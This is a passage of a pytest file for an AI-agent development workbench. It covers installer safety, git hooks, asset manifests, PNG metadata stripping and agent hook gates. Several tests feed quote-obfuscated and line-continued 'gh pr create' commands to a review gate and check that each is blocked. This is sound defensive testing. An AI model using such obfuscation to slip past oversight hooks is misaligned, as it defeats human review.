 assert hit_tr;p_iccp=tp/'iccp.png';p_iccp.write_bytes(b'\x89PNG\r\n\x1a\n'+ih+_ch(b'iCCP',b'P3\x00\x00'+zlib.compress(b'fake-icc-profile'))+id_ok+ie);p_gama=tp/'gama.png';p_gama.write_bytes(b'\x89PNG\r\n\x1a\n'+ih+_ch(b'gAMA',struct.pack('>I',100000))+id_ok+ie);p_chrm=tp/'chrm.png';p_chrm.write_bytes(b'\x89PNG\r\n\x1a\n'+ih+_ch(b'cHRM',struct.pack('>8I',1,2,3,4,5,6,7,8))+id_ok+ie)
 for bad_p in(p_iccp,p_gama,p_chrm):
  hit_bp=False
  try:cr.prepare_visual_attachments([],[str(bad_p)])
  except ValueError:hit_bp=True
  assert hit_bp
 p_anc=tp/'anc.png';p_anc.write_bytes(b'\x89PNG\r\n\x1a\n'+ih+_ch(b'ruSt',b'CUSTOM_UNKNOWN_PAYLOAD')+id_ok+ie);att_anc,_=cr.prepare_visual_attachments([],[str(p_anc)]);assert b'CUSTOM_UNKNOWN_PAYLOAD' not in att_anc[0][1]
def test_fast_w4_r53_r54_skill_file_collision_and_quarantine_report(tmp_path):
 tp=tmp_path;import io as _io,contextlib as _cl,sys as _sys
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import install as _inst;arch=_load_script('arch_r54',REPO/'bin'/_S14);h_col=tp/'hcol';_fast_no_orca(h_col);e_col=dict(_ec(h_col),FACTORIO_BIN=_H0,WB_SKIP_VAULT_SEED='1');f_sk=h_col/_S68;f_sk.parent.mkdir(parents=True,exist_ok=True);f_sk.write_text('PRECIOUS_USER_REGULAR_FILE\n')
 with _inproc_env(e_col):
  assert _inst.main([])!=0 and f_sk.is_file()and f_sk.read_text()=='PRECIOUS_USER_REGULAR_FILE\n';assert _inst.main([_C8])!=0 and f_sk.is_file()and f_sk.read_text()=='PRECIOUS_USER_REGULAR_FILE\n'
 s_lab=tp/'s54';s_lab.mkdir();(s_lab/'new.txt').write_text('NEW54\n');v_dir=tp/'v54';d_out=v_dir/'Plans/out54';d_out.mkdir(parents=True);(d_out/'01_first.txt').write_text('FIRST54\n');(d_out/'02_second.txt').write_text('SECOND54\n');st_dir=tp/'st54';orig_lex=arch._linux_rename_exchange;swapped=[False]
 def _swap_first_before_qmove(pa,pb,*a,**kw):
  if not swapped[0]and str(pa)=='01_first.txt':
   swapped[0]=True;b=kw['src_dir_fd'];os.unlink('01_first.txt',dir_fd=b);c=os.open('01_first.txt',os.O_WRONLY|os.O_CREAT|os.O_EXCL,0o644,dir_fd=b);os.write(c,b'UNRELATED_FIRST_54\n');os.close(c)
  return orig_lex(pa,pb,*a,**kw)
 err_buf=_io.StringIO();arch._linux_rename_exchange=_swap_first_before_qmove
 try:
  with _inproc_env(_ec(tp),{_S11:str(v_dir),_S0:str(st_dir)}),_cl.redirect_stderr(err_buf):
   assert arch.main([str(s_lab),str(d_out),'--overwrite'])==0
 finally:arch._linux_rename_exchange=orig_lex
 err_txt=err_buf.getvalue();assert 'untouched' not in err_txt.lower()and 'quarantine' in err_txt.lower()and '.wb-rmq-' in err_txt;assert any(p.read_text()=='UNRELATED_FIRST_54\n' for p in st_dir.rglob('01_first.txt'))
def test_r53_repo_scope_documents_vault_and_python_chained_file(tmp_path):
 tp=tmp_path;import sys as _sys,time as _tm
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import install as _inst,wbverify as _wbv;rg=REAL_GIT;h=tp/'h53';_fast_no_orca(h);e=dict(_ec(h),FACTORIO_BIN=_H0);docs_r=h/'Documents/personal-notes';bare_r=h/'code/mirror.git';app_r=h/'code/org/sub/app';v_r=h/'vault';v_bare=tp/'vbare53.git';app_bare=tp/'abare53.git';_init_bare(v_bare,e);_init_bare(app_bare,e);_init_bare(bare_r,e);_g(rg,tp,e,'init','-q','-b','main',str(docs_r));_stub(docs_r/_S40,'#!/bin/sh\necho DOCS_UNTOUCHED\n');_g(rg,tp,e,'init','-q','-b','main',str(app_r));_setup_repo_cfg(app_r,app_bare,e);(app_r/'x.rs').write_text('1\n');_gac(app_r,e,'c1','x.rs');(app_r/'.git/hooks/config.json').write_text('{"ok": 54}\n');py_stamp=tp/'py_chained_mp.ok';_stub(app_r/_S40,f'#!/usr/bin/env python3\nimport json, multiprocessing as mp, os, pathlib, sys\ndef _w(x): return x + 1\nif __name__ == "__main__":\n hp = pathlib.Path(__file__)\n assert hp.name == "pre-push" and os.path.basename(sys.argv[0]) == "pre-push"\n assert json.loads((hp.parent / "config.json").read_text())["ok"] == 54\n ctx = mp.get_context("spawn")\n with ctx.Pool(1) as pool:\n  assert pool.map(_w, [41]) == [42]\n pathlib.Path({str(py_stamp)!r}).write_text("ok")\n');assert _rc0([str(REPO/'bin/wb-git-pre-push'),_S38,_S30,str(app_r),_S16],e);v_r.mkdir(parents=True,exist_ok=True);_g(rg,tp,e,'init','-q','-b','main',str(v_r));_setup_repo_cfg(v_r,v_bare,e)
 with _inproc_env(e):assert _inst.main([_C8,_G3,'repo'])==0
 assert not _wbv._is_our_managed_hook(docs_r/_S40)and _run_t([rg,'-C',str(docs_r),_S31,_S37,_A3,_S2],e).returncode!=0;assert not(bare_r/'wb-hooks').exists();assert _rc0([rg,'-C',str(app_r),'push',_S34,'main'],dict(e,REVIEW_SKIP='t53'))and py_stamp.is_file();(v_r/'Note.md').write_text('# Clean note\n');_gac(v_r,e,'vn1','-A');assert _rc0([rg,'-C',str(v_r),'push',_S34,'main'],e);(v_r/'SHA256SUMS').write_text('0'*64+'  missing_vault_asset.bin\n');_gac(v_r,e,'vn2','SHA256SUMS');assert _run_t([rg,'-C',str(v_r),'push',_S34,'main'],e).returncode!=0;wbs_bin=_lbin(h,_S27);_run_t([wbs_bin],e);samples=[]
 for _ in range(5):
  t0=_tm.perf_counter();rw=_run_t([wbs_bin],e);samples.append((_tm.perf_counter()-t0)*1000.0);assert rw.returncode==0
 samples.sort();lim=600.0 if os.environ.get('WB_CI_RELAXED_PERF')=='1' else 150.0;assert samples[2]<=lim;reg_f=h/_S10/'git-hooks/repo-installs.json'
 if reg_f.exists():reg_f.unlink()
 with _inproc_env(e):assert _inst.main([_S20])==0
 assert not _wbv._is_our_managed_hook(app_r/_S40)and _run_t([rg,'-C',str(app_r),_S31,_S37,_A3,_S2],e).returncode!=0;assert not(v_r/_S79).exists()and _run_t([rg,'-C',str(v_r),_S31,_S37,_A3,_S2],e).returncode!=0
def test_fast_w2_r55_python_hook_startup_isolation(tmp_path):
 c=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv;d=c/'hd55';d.mkdir();r=c/'r55';(r/'multiprocessing').mkdir(parents=True);(r/'multiprocessing/__init__.py').write_text('raise RuntimeError("CHECKOUT_MP_HIJACK")\n');ok=c/'mp55.ok';_stub(d/_S8,f'#!/usr/bin/env python3\nimport multiprocessing as mp, pathlib\nassert "CHECKOUT_MP_HIJACK" not in pathlib.Path(mp.__file__).read_text()\npathlib.Path({str(ok)!r}).write_text("ok")\n');assert _wbv._invoke_chained_hook_preserving_basename(d/_S8,[],b'',str(r),None)==0 and ok.is_file()
def test_fast_w1_w3_w4_r55_receipt_preserve_adapter_suffix_and_archive_mode(tmp_path):
 c=tmp_path;import sys as _sys
 for p in(str(REPO),str(REPO/'lib')):
  if p not in _sys.path:_sys.path.insert(0,p)
 cr=_load_script('cr_r55',REPO/'bin'/_S6);wbr=_load_script('wbr_r55',REPO/'bin'/_S66);arch=_load_script('arch_r55',REPO/'bin'/_S14);sk_txt=(REPO/'skills/cross-review/SKILL.md').read_text();assert 'codex:F1:' in sk_txt and '--goal' in sk_txt and 'Question' in sk_txt;pf=c/'p55.md';pf.write_text('# Plan\n');h=c/'h55';e=_ec(h);_stub(h/_S57,'#!/bin/sh\ncat >/dev/null\nprintf "Verdict: ISSUES\\n### Major: m1\\n- m2\\n"\n');n_inc=c/'ninc.md';n_inc.write_text('codex:F1: Fixed.\n');n_all=c/'nall.md';n_all.write_text('codex:F1: Fixed.\ncodex:F2: Rejected.\n')
 with _inproc_env(e,{_S0:str(c/'crs55')}):
  assert cr.main([_S9,_A0,_S32,'plan',_S33,'g55','--file',str(pf),_S73,'1'])==0;assert cr.main([_S9,_A0,_S32,'plan',_S33,'wrong-goal','--file',str(pf),_S73,'2',_S84,str(n_all)])==0;assert json.loads((c/'crs55/cross-review/latest.json').read_text())['verdict']==_K4;assert cr.main([_S9,_A0,_S32,'plan',_S33,'g55','--file',str(pf),_S73,'2',_S84,str(n_inc)])==0;assert json.loads((c/'crs55/cross-review/latest.json').read_text())['verdict']==_K4;assert cr.main([_S9,_A0,_S32,'plan',_S33,'g55','--file',str(pf),_S73,'2',_S84,str(n_all)])==0;assert json.loads((c/'crs55/cross-review/latest.json').read_text())['verdict']=='adjudicated_ok'
 l1='INFO bevy_render::renderer: AdapterInfo { name: "NVIDIA RTX 2000 Ada", device_type: DiscreteGpu, backend: Vulkan } - Device lost, falling back to software';assert wbr.verify_adapter_records(_S51,wbr.extract_selected_adapter_records(l1))[0]is False;l2='{"event":"selected_adapter","name":"NVIDIA RTX 2000 Ada","device_type":"DiscreteGpu","backend":"Vulkan","status":"Device lost"}';assert wbr.verify_adapter_records(_S51,wbr.extract_selected_adapter_records(l2))[0]is False;s=c/'lab55';s.mkdir();(s/'priv.toml').write_text('x = 1\n');os.chmod(s/'priv.toml',0o600);(s/'priv.sh').write_text(_P2);os.chmod(s/'priv.sh',0o700);v=c/'v55';(v/_N4).mkdir(parents=True);dst=v/_N4/'2026-12-27-lab55'
 with _inproc_env(e,{_S11:str(v)}):assert arch.main([str(s),str(dst)])==0
 assert((dst/'priv.toml').lstat().st_mode&0o777)==0o600 and((dst/'priv.sh').lstat().st_mode&0o777)==0o700
def test_fast_w4_w7_r55_bin_ownership_and_streaming_manifest_budget(tmp_path):
 c=tmp_path;import sys as _sys,time as _tm
 for p in(str(REPO),str(REPO/'lib')):
  if p not in _sys.path:_sys.path.insert(0,p)
 import install as _inst,wbverify as _wbv;wbs=_load_script('wbs_r55',REPO/'bin'/_S27);rg=REAL_GIT;h=c/'hb55';_fast_no_orca(h);e=dict(_ec(h),FACTORIO_BIN=_H0);(h/_S22).mkdir(parents=True,exist_ok=True);ub=h/_S22/_S66;ub.write_text('#!/bin/sh\necho USER_WBRUN_55\n');ub.chmod(0o755)
 with _inproc_env(e):
  assert _inst.run_install_with_rollback(_inst.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=True,check_after=False,tx_id='',read_only=False))!=0;assert _inst.run_install_with_rollback(_inst.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))!=0
 assert ub.read_text()=='#!/bin/sh\necho USER_WBRUN_55\n';ub.unlink()
 with _inproc_env(e):assert _inst.main([])==0
 ub.write_text('#!/bin/sh\necho MODIFIED_POST_INSTALL_55\n')
 with _inproc_env(e):assert _inst.main([_S20])==0
 assert ub.is_file()and 'MODIFIED_POST_INSTALL_55' in ub.read_text()and not(h/_S22/_R7).exists();r=c/'big55';b=c/'big55.git';_init_bare(b,e);_g(rg,c,e,'init','-q','-b','main',str(r));_setup_repo_cfg(r,b,e);(r/_A5).mkdir(parents=True);(r/'assets/a.glb').write_bytes(b'GLB');big_doc={_A5:[{'path':'a.glb','note':'x'*120}for _ in range(2200)]};(r/_H5).write_text(json.dumps(big_doc));_gac(r,e,'big','.');_push_seed(r,e,'main');t0=_tm.perf_counter();res_sh=_wbv.verify_committed_tree_manifests(str(r),rev='HEAD',verify_hashes=False,max_manifest_blob_bytes=65536);el_ms=(_tm.perf_counter()-t0)*1000.0;assert res_sh.get('deferred_oversized')is True and res_sh.get('transient_error')is True and el_ms<120.0;assert _wbv.verify_committed_tree_manifests(str(r),rev='HEAD',verify_hashes=False)['ok']is True

def test_fast_w2_w6_dict_glb_manifest_and_markdown_link_dates(tmp_path):
 c=tmp_path;import sys as _sys
 for p in(str(REPO),str(REPO/'lib')):
  if p not in _sys.path:_sys.path.insert(0,p)
 import wbvault as _wbvault,wbverify as _wbv;rg=REAL_GIT;e=_ec(c)
 assert _wbv.normalize_manifest_relpath('mesh.glb\n')is None and _wbv.normalize_manifest_relpath('mesh.glb\r')is None
 r=c/'litho';_g(rg,c,e,'init','-q','-b','main',str(r));_g(rg,r,e,_S31,_S50,_B3);_g(rg,r,e,_S31,_S52,'T')
 gdir=r/'assets/glb';gdir.mkdir(parents=True)
 b1=b'glTF_DECK_PLATE';b2=b'glTF_SHOWCASE_ARCH'
 (gdir/'deck.glb').write_bytes(b1);(gdir/'arch.glb').write_bytes(b2)
 mdoc={
  'schema_version':'2.0',
  'assets':{'deck':{'glb_file':'glb/deck.glb','glb_bytes':len(b1)}},
  'showcase_assets':{'arch':{'glb_file':'glb/arch.glb','glb_bytes':len(b2)}},
 }
 (gdir/'biogenesis_glb_manifest.json').write_text(json.dumps(mdoc));_gac(r,e,'ok','.')
 res_ok=_wbv.verify_committed_tree_manifests(str(r),rev='HEAD',verify_hashes=True,check_disk_hashes=True)
 assert res_ok['ok']is True and res_ok['assets_checked']==2
 mdoc_bad=json.loads(json.dumps(mdoc));mdoc_bad['assets']['missing']={'glb_file':'glb/uncommitted.glb','glb_bytes':10}
 (gdir/'biogenesis_glb_manifest.json').write_text(json.dumps(mdoc_bad));_gac(r,e,'gap','assets/glb/biogenesis_glb_manifest.json')
 res_gap=_wbv.verify_committed_tree_manifests(str(r),rev='HEAD',verify_hashes=False)
 assert res_gap['ok']is False and any('assets/glb/uncommitted.glb' in err for err in res_gap['errors'])
 mdoc_conf={'assets':{'deck':{'path':'glb/deck.glb','glb_file':'glb/other.glb'}}}
 (gdir/'biogenesis_glb_manifest.json').write_text(json.dumps(mdoc_conf));_gac(r,e,'conf','assets/glb/biogenesis_glb_manifest.json')
 assert _wbv.verify_committed_tree_manifests(str(r),rev='HEAD',verify_hashes=False)['ok']is False
 mdoc_sz={'assets':{'deck':{'glb_file':'glb/deck.glb','glb_bytes':len(b1)+99}}}
 (gdir/'biogenesis_glb_manifest.json').write_text(json.dumps(mdoc_sz));_gac(r,e,'bad_sz','assets/glb/biogenesis_glb_manifest.json')
 res_sz=_wbv.verify_committed_tree_manifests(str(r),rev='HEAD',verify_hashes=True,check_disk_hashes=False)
 assert res_sz['ok']is False and any('byte count' in err for err in res_sz['errors'])
 mdoc_fdict={'files':{'deck':{'glb_file':'glb/deck.glb'}}}
 (gdir/'biogenesis_glb_manifest.json').write_text(json.dumps(mdoc_fdict));_gac(r,e,'fdict','assets/glb/biogenesis_glb_manifest.json')
 assert _wbv.verify_committed_tree_manifests(str(r),rev='HEAD',verify_hashes=False)['ok']is False
 assert _wbvault._parse_start_here_blocks(['### [Audit](../Plans/2026-12-26.md)\n','- item\n'],1)[0]is None
 assert _wbvault._parse_start_here_blocks(['### [[2026-12-26]]\n','- item\n'],1)[0]=='subheading'
 v=c/'vault';(v/'Projects').mkdir(parents=True)
 (v/'Projects/Skyblock.md').write_text(
  '# Skyblock\n\n## Next session (start here)\n'
  '- **2026-12-27 | Round 33 Gate B** · [Visual audit](../Plans/Gate_(B)/2026-12-26-gate-b.md)\n'
  '- **2026-12-25 | Round 28** · [[2026-12-24-plan|Round 28 Plan]]\n\n'
  '## Concept Summary\nKeep me.\n'
 )
 rc_c,msg_c=_wbvault.compact_project(str(v),'Skyblock')
 assert rc_c==0 and '2026-12-27' in(v/'Projects/Skyblock.md').read_text()and '2026-12-25' in(v/'Projects/Skyblock - History.md').read_text()


def test_r56_audit_fixes(tmp_path: Path):
    import hashlib
    import shutil
    env = _ec(tmp_path)
    rg = REAL_GIT

    # 1. Real Antigravity payload (with WaitMsBeforeAsync, conversationId, factorio cwd, transcriptPath)
    # must stay on the pure /bin/sh fast-path without spawning python3.
    spy_bin = tmp_path / "spy-bin"
    spy_bin.mkdir()
    py_log = tmp_path / "python-spawned.log"
    real_py = shutil.which("python3")
    assert real_py
    _stub(
        spy_bin / "python3",
        f"#!/bin/sh\necho \"$*\" >> {str(py_log)!r}\nexec {real_py!r} \"$@\"\n",
    )
    for tool in ("dirname", "grep", "printf", "cat"):
        found = shutil.which(tool)
        if found:
            (spy_bin / tool).symlink_to(found)
    sh_exe = "/bin/dash" if os.path.isfile("/bin/dash") else "/bin/sh"
    real_agy_payload = json.dumps({
        "hookEventName": "PreToolUse",
        "conversationId": "afc90efd-be07-40fe-8cd5-5d016678ce63",
        "cwd": "/home/user/orca/workspaces/lithogenesis/factorio-travel-setup",
        "transcriptPath": "/home/user/.gemini/antigravity-cli/brain/afc90efd/transcript.jsonl",
        "toolCall": {
            "name": "run_command",
            "args": {
                "CommandLine": "git status -sb && pytest -q tests/test_sim.py",
                "WaitMsBeforeAsync": 5000,
                "toolSummary": "Check status and run unit tests",
            },
        },
    })
    spy_env = dict(env, PATH=f"{spy_bin}:/bin:/usr/bin", WB_HOOK_ADAPTER="antigravity")
    for hook_sh in ("wait-guard.sh", "review-gate.sh", "helper-hint.sh"):
        res = subprocess.run([sh_exe, str(REPO / "hooks" / hook_sh)], input=real_agy_payload, env=spy_env, capture_output=True, text=True)
        assert res.returncode == 0 and res.stdout == ""
    assert not py_log.exists(), f"fast-path leaked to python3: {py_log.read_text()}"

    # Genuine triggers must still run Python and enforce blocks/hints (including quoted gh bypasses and C-style for((;;)))
    cfor_payload = json.dumps({
        "hookEventName": "PreToolUse",
        "conversationId": "c1",
        "toolCall": {"name": "run_command", "args": {"CommandLine": "for ((;;)); do echo poll; done", "WaitMsBeforeAsync": 5000}},
    })
    r_cfor = subprocess.run([sh_exe, str(REPO / "hooks" / "wait-guard.sh")], input=cfor_payload, env=spy_env, capture_output=True, text=True)
    assert json.loads(r_cfor.stdout)["decision"] == "deny"

    for gh_cmd in (
        "gh pr create --title x",
        "g'h' p\"r\" c'r'eate --title x",
        "g''''''h p\"\"\"\"r cre'ate' --title x",
        "g\\\nh pr cre\\\nate --title x",
        "gh $sub --title x",
    ):
        gh_pl = json.dumps({
            "hookEventName": "PreToolUse",
            "conversationId": "c1",
            "toolCall": {"name": "run_command", "args": {"CommandLine": gh_cmd, "WaitMsBeforeAsync": 5000}},
        })
        r_gh = subprocess.run([sh_exe, str(REPO / "hooks" / "review-gate.sh")], input=gh_pl, env=spy_env, capture_output=True, text=True)
        assert json.loads(r_gh.stdout)["decision"] == "deny", f"failed to block {gh_cmd}"

    # Fail-closed fallback with python3 deliberately unavailable must still block line-continued and repeated-quote gh commands
    nopy_bin = tmp_path / "nopy-bin"
    nopy_bin.mkdir()
    for tool in ("dirname", "grep", "printf", "cat"):
        found = shutil.which(tool)
        if found:
            (nopy_bin / tool).symlink_to(found)
    nopy_env = {"PATH": str(nopy_bin), "WB_HOOK_ADAPTER": "antigravity"}
    for gh_cmd in ("g''''''h pr create --title x", "g\\\nh pr cre\\\nate --title x"):
        gh_pl = json.dumps({"hookEventName": "PreToolUse", "toolCall": {"name": "run_command", "args": {"CommandLine": gh_cmd}}})
        r_np = subprocess.run([sh_exe, str(REPO / "hooks" / "review-gate.sh")], input=gh_pl, env=nopy_env, capture_output=True, text=True)
        assert r_np.returncode == 0 and json.loads(r_np.stdout)["decision"] == "deny"
    r_np_safe = subprocess.run([sh_exe, str(REPO / "hooks" / "review-gate.sh")], input=real_agy_payload, env=nopy_env, capture_output=True, text=True)
    assert r_np_safe.returncode == 0 and r_np_safe.stdout == ""

    # Large quote-heavy payload (>4096 chars with thousands of quotes and g..h) must run linearly without O(N^2) shell stall
    import time as _t56
    big_quoted_cmd = "echo gh " + ("'quoted_segment' \"double_quoted\" " * 1200)
    big_pl = json.dumps({"hookEventName": "PreToolUse", "conversationId": "c-big", "toolCall": {"name": "run_command", "args": {"CommandLine": big_quoted_cmd}}})
    assert len(big_pl) > 40_000
    t0_big = _t56.perf_counter()
    r_big = subprocess.run([sh_exe, str(REPO / "hooks" / "review-gate.sh")], input=big_pl, env=spy_env, capture_output=True, text=True)
    assert r_big.returncode == 0 and r_big.stdout == "" and (_t56.perf_counter() - t0_big) < 0.5
    r_big_nopy = subprocess.run([sh_exe, str(REPO / "hooks" / "review-gate.sh")], input=big_pl, env=nopy_env, capture_output=True, text=True)
    assert r_big_nopy.returncode == 0 and r_big_nopy.stdout == ""

    # helper-hint.sh reaches Python for all supported command variants (including literal tabs)
    for idx_hh, hh_cmd in enumerate((
        "git worktree add ../wt feat",
        "orca worktree rm --worktree id:1",
        "wt\trm old-task",
        "blender --background scene.blend -P export.py",
        "factorio --test-scenario mod/test",
        "cargo\ttest --workspace",
        "cargo clippy --workspace",
    )):
        hh_pl = json.dumps({
            "hookEventName": "PreToolUse",
            "conversationId": f"hh-{idx_hh}",
            "toolCall": {"name": "run_command", "args": {"CommandLine": hh_cmd, "WaitMsBeforeAsync": 5000}},
        })
        r_hh = subprocess.run([sh_exe, str(REPO / "hooks" / "helper-hint.sh")], input=hh_pl, env=spy_env, capture_output=True, text=True)
        assert r_hh.returncode == 0 and "Helper hint" in r_hh.stdout, f"missed hint on {hh_cmd}"

    # 2. agy 1.6.6 tool-denial adapter command generation + denial handling in cross-review
    cr_mod = _load_script("cr_r56", REPO / "bin" / "cross-review")
    agy_stub_bin = tmp_path / "agy-bin"
    agy_stub_bin.mkdir()
    _stub(agy_stub_bin / "agy", "#!/bin/sh\nexit 0\n")
    with _inproc_env(env, {"PATH": f"{agy_stub_bin}:{env['PATH']}"}):
        agy_cmd, _agy_env = cr_mod.reviewer_command("antigravity", model="gemini-4-carbon-high")
    settings_arg = json.loads(agy_cmd[agy_cmd.index("--settings") + 1])
    assert settings_arg["toolPermission"] == "strict"
    assert settings_arg["allowNonWorkspaceAccess"] is False
    denied_set = set(settings_arg["permissions"]["deny"])
    for pat in ("edit_file(*)", "sed_file(*)", "multi_replace_file_content(*)", "run_command(*)", "invoke_subagent(*)", "run_workflow(*)", "schedule(*)"):
        assert pat in denied_set
    ok_den, msg_den, st_den, _raw_den = cr_mod._parse_agy_result(
        json.dumps({"event": "result", "result": {"status": "ERROR", "error": "Tool call denied by strict permissions: sed_file", "response": ""}})
    )
    assert not ok_den and st_den == "ERROR" and "sed_file" in msg_den

    # 3. memory-inject skips sqlite open per-project even when ANOTHER project has uninjected memories in mem_dir
    mem_mod = _load_script("mi_r56", REPO / "hooks" / "memory-inject.py")
    mem_dir = tmp_path / "mem56"
    mem_dir.mkdir(mode=0o700)
    st_dir = tmp_path / "mem_state56"
    st_dir.mkdir(mode=0o700)
    proj_dir = tmp_path / "code" / "game56"
    other_proj = tmp_path / "code" / "other56"
    for pd in (proj_dir, other_proj):
        pd.mkdir(parents=True)
        _g(rg, pd, env, "init", "-q", "-b", "main")
    proj_id_a = mem_mod.wbmemory.canonical_project_id(str(proj_dir))
    proj_id_b = mem_mod.wbmemory.canonical_project_id(str(other_proj))
    (mem_dir / "feedback_global_rule.md").write_text(
        "---\nname: Global slice rule\ntype: feedback\nscope: global\ntags: slice, subagent\n---\nSplit >5-file tracks.\n",
        encoding="utf-8",
    )
    (mem_dir / "feedback_other_proj.md").write_text(
        f"---\nname: Other project rule\ntype: feedback\nscope: project\nproject: '{proj_id_b}'\ntags: slice, subagent\n---\nOther project secret.\n",
        encoding="utf-8",
    )
    assert proj_id_a and proj_id_b and proj_id_a != proj_id_b
    cfg56 = dict(mem_mod.wbconf.DEFAULTS, name="User", memory_trigger_ask=False)
    now56 = mem_mod.datetime.datetime(2026, 12, 30, 11, 0, 0)
    with _inproc_env(env, {"FACTORIO_WB_MEMORY_DIR": str(mem_dir)}):
        hit1 = mem_mod.decide({"event": "prompt", "prompt": "split subagent slice", "session_id": "s56", "cwd": str(proj_dir)}, cfg56, str(st_dir), now56)
        assert hit1 is not None and "Other project secret" not in hit1["context"]
        orig_open = mem_mod.wbmemory.open_cache
        open_calls = []
        mem_mod.wbmemory.open_cache = lambda *a, **kw: (open_calls.append(1), orig_open(*a, **kw))[1]
        try:
            hit2 = mem_mod.decide({"event": "pre_tool", "tool": "shell", "command": "cargo test", "session_id": "s56", "cwd": str(proj_dir)}, cfg56, str(st_dir), now56)
            assert hit2 is None
            assert len(open_calls) == 0, "expected project-scoped session exhaustion to skip sqlite open_cache despite other project memory"
        finally:
            mem_mod.wbmemory.open_cache = orig_open

    # 4. wb-verify default verifies committed-blob SHA-256 hashes (matching wb-git-pre-push)
    wbv_cli = _load_script("wbv_cli_r56", REPO / "bin" / "wb-verify")
    assets_dir = proj_dir / "assets"
    assets_dir.mkdir(parents=True)
    (assets_dir / "keep.glb").write_bytes(b"NEW_R34_GLB_BYTES")
    (assets_dir / "r33_phase1_glb_manifest.json").write_text(
        json.dumps({"assets": [{"path": "keep.glb", "sha256": hashlib.sha256(b"OLD_R33_GLB_BYTES").hexdigest()}]}),
        encoding="utf-8",
    )
    _g(rg, proj_dir, env, "config", "user.email", "t@e.com")
    _g(rg, proj_dir, env, "config", "user.name", "T")
    _gac(proj_dir, env, "stale r33 manifest", ".")
    assert wbv_cli.main(["--repo", str(proj_dir)]) == 1
    assert wbv_cli.main(["--repo", str(proj_dir), "--path-only"]) == 0

    # 5. wbvault.project_bloat_info skips false warning on already-compact or empty start-here >25KB pages
    import sys as _sys
    if str(REPO / "lib") not in _sys.path:
        _sys.path.insert(0, str(REPO / "lib"))
    import importlib
    import wbclean as _wbc56
    import wbvault as _wbv56
    importlib.reload(_wbv56)
    importlib.reload(_wbc56)
    compact_big = tmp_path / "Skyblock.md"
    static_tail = "## Concept Summary\n\n" + ("Static architecture reference line.\n" * 800)
    compact_big.write_text(
        "# Skyblock\n\n## Next session (start here)\n\n- **2026-12-30, Wave 19.** Active single block.\n  - Step 1.\n\n" + static_tail,
        encoding="utf-8",
    )
    assert compact_big.stat().st_size > 28_000
    assert _wbv56.project_bloat_info(compact_big) is None
    empty_sh_big = tmp_path / "SkyblockEmptySh.md"
    empty_sh_big.write_text("# Skyblock\n\n## Next session (start here)\n\n" + static_tail, encoding="utf-8")
    assert _wbv56.project_bloat_info(empty_sh_big) is None
    no_sh_big = tmp_path / "ReferenceOnly.md"
    no_sh_big.write_text("# ReferenceOnly\n\n" + static_tail, encoding="utf-8")
    assert _wbv56.project_bloat_info(no_sh_big) is None
    uncompact_big = tmp_path / "SkyblockUncompact.md"
    uncompact_big.write_text(
        "# Skyblock\n\n## Next session (start here)\n\n- **2026-12-30, Wave 19.** Active.\n\n- **2026-12-27, Wave 18.** Older.\n\n" + static_tail,
        encoding="utf-8",
    )
    assert _wbv56.project_bloat_info(uncompact_big) is not None

    # 6. wbclean.clean_dev_caches requires executable live agy, preserves newest rollback + recent backups, and sweeps aged extras
    fake_home = tmp_path / "clean-home"
    lbin = fake_home / ".local" / "bin"
    lbin.mkdir(parents=True)
    live_agy = lbin / "agy"
    now_ts = 1_798_700_000.0
    old_aged_ns = int((now_ts - 72 * 3600) * 1_000_000_000)
    recent_ns = int((now_ts - 1800) * 1_000_000_000)
    aged_backup = lbin / f"agy.{old_aged_ns}.old"
    newest_backup = lbin / f"agy.{recent_ns}.old"
    for bf in (aged_backup, newest_backup):
        bf.write_bytes(b"#!/bin/sh\necho old\n" + (b"#" * 4096))
        bf.chmod(0o755)
        os.utime(bf, (now_ts - 90 * 3600, now_ts - 90 * 3600))
    with _inproc_env(_ec(fake_home)):
        assert str(fake_home) in _wbc56.wbconf.state_dir("wt")
        # Non-executable live agy -> nothing deleted
        live_agy.write_text("#!/bin/sh\necho broken\n", encoding="utf-8")
        live_agy.chmod(0o644)
        _wbc56.clean_dev_caches(
            home_dir=fake_home, tmp_dir=tmp_path / "empty-tmp",
            prune_cli_backups=True, dry_run=False, now=now_ts,
        )
        assert aged_backup.is_file() and newest_backup.is_file()
        # Damaged (non-executable) newer backup must NOT evict the older executable rollback copy
        damaged_newer_ns = int((now_ts - 36 * 3600) * 1_000_000_000)
        damaged_newer = lbin / f"agy.{damaged_newer_ns}.old"
        damaged_newer.write_bytes(b"corrupt")
        damaged_newer.chmod(0o644)
        newest_backup.unlink()
        live_agy.chmod(0o755)
        _wbc56.clean_dev_caches(
            home_dir=fake_home, tmp_dir=tmp_path / "empty-tmp",
            prune_cli_backups=True, dry_run=False, now=now_ts,
        )
        assert aged_backup.is_file(), "valid older executable rollback must be retained when newer backup is non-executable"
        assert not damaged_newer.exists()
        # Executable newer rollback -> aged extra swept, newest executable rollback preserved
        newest_backup.write_bytes(b"#!/bin/sh\necho newest\n")
        newest_backup.chmod(0o755)
        os.utime(newest_backup, (now_ts - 90 * 3600, now_ts - 90 * 3600))
        cres = _wbc56.clean_dev_caches(
            home_dir=fake_home, tmp_dir=tmp_path / "empty-tmp",
            prune_cli_backups=True, dry_run=False, now=now_ts,
        )
        assert live_agy.is_file() and newest_backup.is_file()
        assert not aged_backup.exists()
        assert any(a.get("kind") == "stale-cli-backup" for a in cres["actions"])
        # Even with keep_newest_cli_backups=0, recent backup (<24h by filename epoch despite old mtime) and microsecond/unknown suffixes are preserved
        usec_recent = lbin / f"agy.{int((now_ts - 600) * 1_000_000)}.old"
        unknown_suffix = lbin / "agy.42.old"
        for extra_bf in (usec_recent, unknown_suffix):
            extra_bf.write_bytes(b"#!/bin/sh\necho keep\n")
            extra_bf.chmod(0o755)
            os.utime(extra_bf, (now_ts - 90 * 3600, now_ts - 90 * 3600))
        _wbc56.clean_dev_caches(
            home_dir=fake_home, tmp_dir=tmp_path / "empty-tmp",
            prune_cli_backups=True, keep_newest_cli_backups=0, dry_run=False, now=now_ts,
        )
        assert newest_backup.is_file() and usec_recent.is_file() and unknown_suffix.is_file()

